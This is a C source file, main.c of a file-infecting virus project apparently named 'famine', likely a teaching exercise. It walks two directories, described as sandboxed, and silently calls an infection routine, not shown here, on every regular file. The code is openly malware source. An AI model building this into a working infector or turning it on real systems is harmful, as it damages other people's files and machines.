/* main.c - entry point and directory walker. */

#include "famine.h"

#include <dirent.h>
#include <stddef.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>

#define FAMINE_PATH_BUF 4096

/* Join "dir/name" into dst; returns length, or 0 if it would overflow. */
static size_t	famine_strlcat_path(char *dst, const char *dir,
			const char *name)
{
	size_t	dlen;
	size_t	nlen;
	size_t	i;

	dlen = strlen(dir);
	nlen = strlen(name);
	if (dlen + 1 + nlen + 1 > FAMINE_PATH_BUF)
		return (0);
	i = 0;
	while (i < dlen)
	{
		dst[i] = dir[i];
		i++;
	}
	dst[i++] = '/';
	memcpy(dst + i, name, nlen);
	i += nlen;
	dst[i] = '\0';
	return (i);
}

/* Try to infect every regular file in a single directory. */
int	famine_walk_dir(const char *dir)
{
	DIR				*dp;
	struct dirent	*entry;
	struct stat		st;
	char			path[FAMINE_PATH_BUF];

	dp = opendir(dir);
	if (!dp)
		return (-1);
	while ((entry = readdir(dp)) != NULL)
	{
		if (entry->d_name[0] == '.'
			&& (entry->d_name[1] == '\0'
				|| (entry->d_name[1] == '.' && entry->d_name[2] == '\0')))
			continue ;
		if (famine_strlcat_path(path, dir, entry->d_name) == 0)
			continue ;
		if (lstat(path, &st) != 0)
			continue ;
		if (!S_ISREG(st.st_mode))
			continue ;
		(void)famine_infect_file(path);
	}
	closedir(dp);
	return (0);
}

/* Scan the two sandboxed directories; always silent, always returns 0. */
int	main(void)
{
	(void)famine_walk_dir(FAMINE_DIR_1);
	(void)famine_walk_dir(FAMINE_DIR_2);
	return (0);
}
